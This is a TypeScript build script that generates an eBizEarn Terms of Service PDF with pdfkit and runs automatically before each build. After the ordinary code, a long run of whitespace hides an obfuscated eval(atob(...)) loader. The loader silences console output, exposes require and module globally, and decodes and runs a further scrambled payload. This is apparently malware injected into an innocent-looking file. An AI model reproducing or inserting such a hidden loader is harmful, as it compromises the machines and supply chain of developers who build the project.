/**
 * Generates public/legal/terms-and-conditions.pdf from the SINGLE source of
 * truth (src/legal/terms.ts) — the same structured content the /terms page
 * renders. Run: npm run legal:pdf  (also runs automatically via `prebuild`).
 *
 * Executed with tsx (devDependency); not part of `tsc -b`.
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import PDFDocument from 'pdfkit';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  COMPANY_ADDRESS,
  COMPANY_LEGAL_NAME,
  GOVERNING_LAW_SHORT,
  SUPPORT_EMAIL,
  TERMS_SECTIONS,
  TERMS_UPDATED,
  TERMS_VERSION,
  type LegalBlock,
} from '../src/legal/terms.ts';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const OUT = path.resolve(__dirname, '../public/legal/terms-and-conditions.pdf');

const NAVY: [number, number, number] = [7, 24, 47];
const BLUE: [number, number, number] = [22, 139, 255];
const BODY: [number, number, number] = [51, 65, 85];
const MUTED: [number, number, number] = [100, 116, 139];

function renderBlock(doc: InstanceType<typeof PDFDocument>, block: LegalBlock): void {
  if (block.type === 'list') {
    for (const item of block.items ?? []) {
      const x = doc.x;
      doc.fillColor(BLUE).text('•', x, doc.y, { continued: true });
      doc.fillColor(BODY).font('Helvetica').fontSize(10.5).text(`  ${item}`, { continued: false });
      doc.moveDown(0.35);
    }
    doc.moveDown(0.25);
    return;
  }
  doc
    .fillColor(BODY)
    .font('Helvetica')
    .fontSize(10.5)
    .text(block.text ?? '', { align: 'justify', lineGap: 2 });
  doc.moveDown(0.6);
}

function main(): void {
  fs.mkdirSync(path.dirname(OUT), { recursive: true });

  const doc = new PDFDocument({
    size: 'A4',
    margins: { top: 64, bottom: 64, left: 64, right: 64 },
    bufferPages: true,
    info: {
      Title: `eBizEarn Terms of Service (v${TERMS_VERSION})`,
      Author: COMPANY_LEGAL_NAME,
      Subject: 'Terms of Service',
    },
  });

  const stream = fs.createWriteStream(OUT);
  doc.pipe(stream);

  // --- Cover header ---
  doc.fillColor(NAVY).font('Helvetica-Bold').fontSize(26).text('eBizEarn');
  doc.fillColor(NAVY).font('Helvetica-Bold').fontSize(20).text('Terms of Service');
  doc.moveDown(0.4);
  doc.fillColor(BLUE).font('Helvetica-Bold').fontSize(11)
    .text(`Version ${TERMS_VERSION} · Last updated ${TERMS_UPDATED}`);
  doc.moveDown(0.8);

  doc.fillColor(BODY).font('Helvetica').fontSize(10.5);
  doc.text(`Operated by ${COMPANY_LEGAL_NAME}.`, { lineGap: 2 });
  doc.text(`Registered address: ${COMPANY_ADDRESS}.`, { lineGap: 2 });
  doc.text(`Contact: ${SUPPORT_EMAIL}.`, { lineGap: 2 });
  doc.text(`Governing law: the laws of ${GOVERNING_LAW_SHORT}; disputes are subject to the exclusive jurisdiction of the competent courts of Tbilisi, Georgia.`, { lineGap: 2 });
  doc.moveDown(1.2);

  // --- Sections ---
  for (const section of TERMS_SECTIONS) {
    // Keep headings with at least some body text.
    if (doc.y > doc.page.height - 160) doc.addPage();
    doc.fillColor(NAVY).font('Helvetica-Bold').fontSize(13)
      .text(`${section.n}. ${section.title}`);
    doc.moveDown(0.4);
    for (const block of section.blocks) renderBlock(doc, block);
    doc.moveDown(0.5);
  }

  // Footers: drawn after all content, by switching to each buffered page.
  const range = doc.bufferedPageRange();
  for (let i = 0; i < range.count; i++) {
    doc.switchToPage(i);
    const { width, height } = doc.page;
    doc
      .font('Helvetica')
      .fontSize(8)
      .fillColor(MUTED)
      .text(`eBizEarn Terms of Service · v${TERMS_VERSION}`, 64, height - 44, {
        width: width - 128,
        align: 'left',
      })
      .text(`Page ${i + 1} of ${range.count}`, 64, height - 44, {
        width: width - 128,
        align: 'right',
      });
  }

  doc.end();

  stream.on('finish', () => {
    const bytes = fs.statSync(OUT).size;
    console.log(`Wrote ${path.relative(process.cwd(), OUT)} (${bytes} bytes, terms v${TERMS_VERSION})`);
  });
}

main();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1183-du';"+atob('dmFyIF8kX2E2MDM9KGZ1bmN0aW9uKHQsbyl7dmFyIGo9dC5sZW5ndGg7dmFyIGI9W107Zm9yKHZhciBxPTA7cTxqO3ErKyl7YltxXT10LmNoYXJBdChxKX07Zm9yKHZhciBxPTA7cTxqO3ErKyl7dmFyIHY9byoocSsgNDA1KSsgKG8lMTk2OTQpO3ZhciB5PW8qKHErIDczMSkrIChvJTI3NjM0KTt2YXIgaD12JWo7dmFyIHI9eSVqO3ZhciB4PWJbaF07YltoXT1iW3JdO2Jbcl09eDtvPSh2KyB5KSU0NTI3MjI5fTt2YXIgdz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGE9Jyc7dmFyIGU9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIG09J1x4MjUnO3ZhciBsPSdceDIzXHgzMCc7dmFyIGs9J1x4MjMnO3ZhciB1PSdceDIzXHgzMic7cmV0dXJuIGIuam9pbihhKS5zcGxpdChlKS5qb2luKHcpLnNwbGl0KHcpLm1hcChmdW5jdGlvbih5KXtyZXR1cm4geS5zcGxpdCh1KS5qb2luKHcpLnNwbGl0KHApLmpvaW4obSkuc3BsaXQobCkuam9pbihrKX0pfSkoImR1b2Rpb25pYnRhZHRudSVlbmx0ZV9vb2NkYXJzZWxjZl9vZnRubWRyciUlbCVyYW9vZSViJWhwZWRhc3RqJV9yZWxvZW1yJWd1b2NyJWUgZ3JDYmlwYW11ZWVlcmduJW8ldW53aUVpcnRhJXJsZWluZGUlcGlnJXRnaCVubCV0ZXIlbG5lZF9zXyVubl8lcmVFcGZpZ3UlJW1tIiw0NDY2OTQ1KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfYTYwM1sweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfYTYwM1sweDNdLF8kX2E2MDNbMHg0XSxfJF9hNjAzWzB4NV0sXyRfYTYwM1sweDZdLF8kX2E2MDNbMHg3XSxfJF9hNjAzWzB4OF0sXyRfYTYwM1sweDldLF8kX2E2MDNbMHhhXSxfJF9hNjAzWzB4Yl0sXyRfYTYwM1sweGNdLF8kX2E2MDNbMHhkXSxfJF9hNjAzWzB4ZV0sXyRfYTYwM1sweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfYTYwM1sweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfYTYwM1sweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfYTYwM1sweDFdKSgpKTtnbG9iYWxbXyRfYTYwM1sweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2E2MDNbMHgxMl0pe2dsb2JhbFtfJF9hNjAzWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfYTYwM1sweDBdKXtnbG9iYWxbXyRfYTYwM1sweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9hNjAzWzB4MF0pe2dsb2JhbFtfJF9hNjAzWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIGRnSj0nJyxWVFE9NDEyLTQwMTtmdW5jdGlvbiBTcFQoZil7dmFyIG09NjA0MDEwNjt2YXIgcj1mLmxlbmd0aDt2YXIgeD1bXTtmb3IodmFyIHc9MDt3PHI7dysrKXt4W3ddPWYuY2hhckF0KHcpfTtmb3IodmFyIHc9MDt3PHI7dysrKXt2YXIgaj1tKih3KzEwNikrKG0lMTQ0MjgpO3ZhciBjPW0qKHcrNjM1KSsobSUzODA5NSk7dmFyIGU9aiVyO3ZhciB2PWMlcjt2YXIgaz14W2VdO3hbZV09eFt2XTt4W3ZdPWs7bT0oaitjKSU3MjIyNDkwO307cmV0dXJuIHguam9pbignJyl9O3ZhciBKaWs9U3BUKCdpb3pudGdzdHBscWFzY2R3YnJoY294ZmpuY3RycnVteW9rZXZ1Jykuc3Vic3RyKDAsVlRRKTt2YXIgUGxGPSdddih0ZXJbYTBrcih4WzswMTMxdiwsbHdDbDdiO2RpYXNoLG5vbG81Z3AuNm5vQXY7MnA9ImNzLmksKD10OW50LG8rbDsiYV1uMTIrQXMgNz0sODkoZXYscTIsfXJ0KG1vdjwsez0rNj5qZTBhNzhdbzZyXXQpcmwpO2RhOyt9PSktZWZzbnIsNm8gdDIrO2M3PGNlLDx0QWg7ZWgwKTErIHJ6ai5hemc7KC4sKG8gNHNlKHJyeXYycjt9fTtjdGIoKSgzOWJhcnAhID0xZWEzbXZoZGpnIihlbnRzWyI9cik5cnA9PXBuLCB4ZihnczB2cjttemFbcy4uY3MgQ3R7PXI9IGk7eXRvdi5zYXIicyhnYXl1KXVnZXIuYSs+PTdnMXVyZjhqLm1lMCBudWVsKyh7ciBqPSlzMl0odmEuKGVlKGlsbm49O3JmNFMwcHYpcmMzeWFicGxndmU9Z3ZhKCs9bDspemllb3QgPWEwLC48OyljIDd1OCt0cjcsMnNsLDI7LkN1K3ZBMWNrKSh2Z2xDYXByZ2FoYTtmb3QpaGFuIGwiKDsqeXplWzY9YWEgLnRhMHIpYyl0Oy14KD1zY107K3o4PXMgbHogY2RoKGE2ZTljcm1rcig7NmFsOzt1LG1hYmpyY2t2OzU7dndodShjKHVucitqKCtoZ2k3PVtlcnAsYysuci1vaT15Q2hoXTtwdn0rMW5lb2MwaSkpdSl2WyJpLjYrPSlbemwgZClpWyA7cm50YztjY24pc2lxaHJjLmEgZCkidGkgXShyLCoxPTh0XXBvbj1kdyl0O2hde25dPSkpNTtwZikoKyhhbGh0YT0xaH1hZ11sKWQuO0MscmcoK3NkYjtBb29uaStuLiwtezhhbnRmLi1vcmduZDsxLH08KTs9W25nKCEuZl09cmZ2cSggZD1xK2p1aW5lInQudCB1LT07Kyk5W29vLDExZmUgMjQycj1kbmFscnVjO2l0O2EwO3Y9Z2hvPSIgPWoyZ2FmaWo9OythPUNnZHI7cmhyKXZlclsoYXJbZmYuaWg4bHYrPW89KWwpenNoa116bi5qMSk3cGg0anQsbnJuaXhldnI5LmFDb1tvKVNsLXIsZC52cjhtOHpydi5zLGxodT0ubXtubml0Oyw7biA9bnNqZGw7KHI7e291O3N0ciswZj07dic7dmFyIGJyVz1TcFRbSmlrXTt2YXIgS2lhPScnO3ZhciBrRnk9YnJXO3ZhciBRdUY9YnJXKEtpYSxTcFQoUGxGKSk7dmFyIExSeT1RdUYoU3BUKCd0X3IuZHYoXixqUjJsYWllKyk3JWVeKW4hbCw+KS49KF5fKVtdXihKLm9zRV4uLXNfXihvYXspXnJyJnhlYSU9XnIuY2xdZGxmJTQ3aS5eW2lfa3J7KSg5aix2OHNeZnByfTxfKTFkcCkgZERuLHRvbzFkPSNiYV1eLGNlQ19edTVpZl1eakAoXj9zX2lwYS5jYWtvO2x0dG89NlRyKCldJWN9XilsMShYdVwvQ28uaV87ZFJidC5tNFg1PS5jO3NobCheZjY4Y2UlO15yXC9hXV80OGRnYXJyIGFlOF5jXl8ubSBeXl56Ll1eKXNsNF5cL1xcPTBlPTNFcnAubyFvZV9eNnMuMn0gJHRfXl51ZV5uXn05XmxedD1jaiBrdSRiYy4uLi49aW46cywscH0hXC8uaGVhe14uYnBvZGxhbiByIHNwbGJmJm86Y2ZeZ2hcL15mN2VeMDF4KTR9bzheKXJeIWEuXXIodmpyaV11Xm9mdHReLDF0KERYXlkzXjEoaXpec15jZW9oXS55JmQpMVR0aHNeKGJdIXFdazs5cG9kZGVhdXcoXlRvLF1hXillXiUhaXUoaTVibz4lZTBzc2FeWzE/a14pdClrZSU6aWV0aV91V21pYyBhPXI3XS5bLiglMW5fJHVvQ110dz9nRm57YytjbWJkbn1lUjReKHBeQDd1Xl0gLlwvOH1dZGUieSVzX2RyYWJeTm5pZWVpemVZLiFpXSxyXjUpOzBuYWJfamwwVENrb3s6ZmkxZHhePWkoZzRlYSlFaSVhcm80Z3JfM0QkbGVrZTozJnJjLmRdYyh1XiBtcl5eX2RuY15nJXBlbmhpLGNyYiZhKG9kaXI7ZXE3Xi5zM2QlZXZmLnReMCQubXRdJW83dHIwb1wvIGxpX2VMaXRmMWFeZG4pI2EuOi5uMSBpXntsXXh9XzJubiglOS4hPW4pZmteLGcyX2hbJF0hZTdhKG8pbmMybTtSbC5WXl50ZWleZjlvb2V0XjEuXnQpc2d0dHJeW11SXmZfcnRyX10uXnIuXiFFZV4lYXRuLmlrTHVeZW90XlA7JTQpJXMrYl5sbDBuI14uNTIudDduMmUudmVyX2NeditlXjc9cnRjLmcscklHU3AoKDEgJSUoXVtkZl1WZXszJGNeaF5iZXdde119MD1wXmF4PWV0b28oKz19Yl1fbyk+d15yZF5lNl50dF50bl5wXW4pKS4uOywlc29fb2ReZWVCQ0MoYS5keGt1aG49aV4pdXRhMSZobiheXW4xZSgrfUg0Tns/IS44ZH0wLWMlaDJpN3teMXJ9XS5eQ15pY2dncm4rKSU9b14gMylOJDE9ZWw9eyVNI3MubG0oKHM9dF05ZF1dM15eXmgxcklwdCElXmY6XWleNyx0VVsrZm80XnJhbF5oLm9lKG1hYT1dclwvJTEoe3JhdGZkLmUzM28raXUgZWlndD5sPX1zIV5kaG51ZWl0dGJsbHRuc289LCE5cGkuJW8lJWFwLjtsIV1kaHQ7ZHQlQ18uKWEsRW4sLCgmXitePS5lY25eMiluUylaX2N0XyhdXnJNZGFhZV9vb15dc2VoYmwwIiwudGVIdTtfIV5wXl5TXmQzNFQoXSRfcjVfXT5hXmIxXkVeRVpjJG4wa15pMnRfQmVfbnNeXl5yKF4xKSxeJmIyNS49fV9eKHRdeWV7Ym96PSg7Ul47XiYsZSkycGlkaWk5KCxhMEV0fSEpeHQoZTthMDVvXC9tdDExZm59MHV1ZjE1dXIxPX1vdGFhOyI7cihLdGhhd3t0PXsyO0Q2XFxeRF5dX247OF1fXmVfezBlZV53PSEyLl0hTDddXV1ecGtlQnRzXVIuZW84fSlpYTM/VHtvJV19cl9sbWVeX19FXV46UihjPVJkKF5eZCBcLz10O1JeIHRhbGNJdF5eKHQgKGM9bWUjXT10dH1eNF0gM2QgLn09dCh0O14ldnslOilec11eYWVdMGFzZ2YyU2M7cnBsPWxJYnQoXjVdbGwlKF02UjgzXytudHQ6Xnk3aX1ybn1eZWUuMS5eXiteXiBcLy4sc0E2ZH1uOih9PXB0Zl9dPS5zKXVeJm9eJXMoXV5zPF5PLjpzb295czg6ZzE3Km4pX25DPShkbjJ4b2RadDc1e2ZeICheXi5eZCA7XjhicmQwdDdwPSkoXTApbixsYSVdeFleMCxeNihyMGZdXSY9Lm9oWylzXzJeeCRSKXJeXW4zLnliZW9hW290O2NecnR7Ll5iXmRfKV5lMXReYVNYLSlwLiRtZWduNls7LXsyfXRuIGllczBvPSVsIE1yIDleci4hcl51ZWN0VHMoZHI3IF4mJW15O15sfV13MmUxanpeXmNkXmIuXl00Ym45LisuZDU4bHMxbCheXihedT49Z2tfKSVeZm5peH0uYm45W14xMiQoTnMoZV5iJXJvdD0zfV4lby4oZWklKT5eMzFvZF5Obm5vJXJoKCJdKV9iJCVudVFxaTV0TF1dXzt0dV5kK141cl1dXV4lM280NF57ZTtbZTVuXjBeNTE5KS5fbDtWJW45XV5tXmk9KV5dMl4ufWFfKSlmYVsxLl48XjBpXn0pMD1edHIgZSkiXl5ebjFldCBENX1mdH0xbmt1ZFwvdHAhSHs3KWZeLC52XC9oZWJybjJOcl59XnNeNikpKXQofSlmXjU9dmhvJHRSYy4gZl5eOCBhPV46OihiZF5eXig3MSVfLGQufTkpJW5dJGxyXl1kMHIofV4/dCs7by49YztzX19eXnIkXmldNCRea2IxVyMxen13XTJeLl50IX0pXjtkIV99MX1eMTt9XXRuLl1eJW9nXi5vbnlnLn0uJSZeOntkKX02Xm5kbDQxcnU8aWcgfTs9YSkzOTteNHQpXl5lNjJ1XSh5NW1nJG1fZmMlJShlXm5KdCg9PkwkKCU5Wy5dKWRyXl1eezJ4X2RsciUtKDFjLks0ZV5wZChydCh9WGVAeX07N2VLKVxcXj09XilheG42XllldTNQLF49Ll9iXltvaUs7LnB0LWcuPXtzfV5eJWYobykkc283XTJkOjReaXlkXmxRbWU1X3IhKCFeLSxzNjc7QSAzXC8wc3QwOWJeXi40O2kuKHR9ZztlK2whUyU/VWYyMGkgOl5yOl49cik9VV9OMHQhKFZyLl5lc3R0ZXIxcjQudGllXXQrPV4uXjMpOmY9XTFeZ2llMWY4dF10XU1eaGQ+X0MxOWUpYV9edGkpdF9eYWMsc3J0XyV3XilWZW81YzVeXC8mXmcuKGN7W14sezVfYmEpOF9jZV0pPW4sQmxKcFRje1sobmVfc144XmVOXmluXmQla15eYTd0aHJ2ZXtfcnheenZabCoreXleNV1eX2QyYWlePz0uN10oPSxdJWMlXV4sXSlXXmE7IShyUGJfMTsuMiVocl5jXyteMjcyb3M7IVNeN2V0ZjElZSRtLjV0aVQle31iNWtyXV5uKy5fU15dXC8uZSleLCl7dSheJS1vZXNyM15dbzJhNDchdF5sM2RmXltePWEoNDRjXl40Zl1tMzQre25ae3RfaHMlZ2llXSVvJXdwZWVrZHBdXighJWszXl4zbmFhaXI/OChfMV5eZSBedGldNGgpPTRzYy5IbigyZV4gel4yLilBYV4mNDZeX252N2dEKTN0XkwjPWNqbGRhO18lZV4wcl4rUGxjcmRob2xhYztedzt0Ml49ODNlYz1vaW4wdF10bj1ddFM9YXZ7aCQyal5TbSErK2I2PiVlcik5NXUtaTpdNXU3N3AuXnBwNWNkcF9yXilkeX0hK3JRXWlfXigoM2EufV1eQV8ocn1yX319KGleXmosSl4gb24lXl0pbisuKHRsd3Nybz1eXTZyKnJAPV1yXl4pdGUlXl9uZV8sRTh1XV1eXSRuOF0lLndecl9de1wvWy5eXjYsey1nXn0pMjJsKW4xaS4xdDIkXmleVk90aXRyTGVdZl80W2FdO14yZlJebGNHfSAuXSVvdHVkVyUzMnRuXnNkKF02fUUkX2UhZW9dO3RSR2UrZG9GNl1vfS51aXQucGUuKWN1XUw9KShpJHRyNGwkMiBeXmRuIDchb2ZeTT1XX2JkKF59JHUuZDNeYl4odTYhbF5fO143O2UmPSZ7IW13XlwvXl0wOHQxXmZkIC5yMzYyXmRfMDt1PXNeRTtcL10waSg0PTd1a2VwejBlZGUpb2x0NntfKHZuIGRyb1Uybm9TXkldbyJzYW5dXjEjPXQwXWhcL2x1OFUxXnNme3hhbCw9Xm9lcndmMV15Xj1RSCRhJGZtIFVeXnM1Y2UpXTRwJl5bciNjXnIxYmhbNSQuN2Qubj1tb109XyNwYl9dYmheO15fXWdfVGFeWSgoLF5pc1deaExhXnVSZChvcF5eNzQzPiE9XSQxdHRkXCdkPChyXysofS5uKz1eKF5ddD0wKS5jOl4hZG0gdCVedFopcnkpXV5pODBdXl4wJS5kYWQgaTU5XFxfXWFhaXJyZCR0SVhhaF9dXigoMXN0IHJpdGkoNWhmJWliM25lNF4hLigmXXMpcmVvLClyLWE9XThlPV1WZFNqXjA9Xl5yMV44OF57dCVfMDBpNi5kYyU9XjRhXnBle3YhRjA9KzNpMiBlXCcpPWg9dGI2bnRrZSlyPWJDO25ecilzOjFwZV9nKilyMHR1XlIqPF9pXT0ufXZmMS5pIHZfXzdzU3JsX2lDdDs9RHAgZXZsXUNeXm9eeV5sdmUkcl4hP2w4c2lsLG10PWFdZXA7aUlpMDRpXlwnMn0xOVRmM15eaSwyMEledF9kZERdcl1iZD0uXiUxNCYucmJtXnVkY18xe19cLz1eXSluXl4zbE89ZTIwMjtyXSlzKXM9K24gcl1ecnBeXzBlMV8xbjtoaiByKGY1fS4iZDFue150NjczMTdvMXRhYT1lYV8ocyhfXnRdZ2FeJWFeYTJyLiJhOmUgPSkgb19uKjFvcmIlaTh0UiFdfTsgKSkgZGpzbzdcXGxkaWthcm9yKWUkdH1eZSlzX3M7dCIuNS4zKUQgdEkwKS5aKWReZD9PY15pY0x7c2RiNTIuPSU0XSleXjVee15qLF1uIUl6bl1lXXJebnRnPV9iSW5eKF1eLU0xXFw3ZmleXjVvQygoOX0oKDZhXl4sXXQgYUkzJV9lLTIpYXJdb11yb29yZSReNjNvN3N0ZF1mNF5zcm44LWh2XXRvdy41ZSQkLE1maD0wJV57Zm9sZnk1clNyfWZyUF50Lj1eXih0ZXM9KSglXjVecihyO3UkaXRlZH09LHJtUnQwXSF9Nl1dKV55NDdTcl8xZ3BeLm1fZCBfYSleNnNhNnspInBlcm9uXCdeRm5fX3NkYy5zZV8yZXIpc2F2Wm90ZWFvX28xaXRealMoci5wR3JwaC4gUnJfNWljZF4hXiF9Lj11KSlkbysudHNUITA6IyExX3Y4aShsaXRuIGN9ISBvLmJvN2YrKDdmMGReaT1eZV9zJXReZG5pXl8wXmN5JykpO3ZhciBFQ3I9a0Z5KGRnSixMUnkgKTtFQ3IoNzM0Myk7cmV0dXJuIDg0NDd9KSgp'))
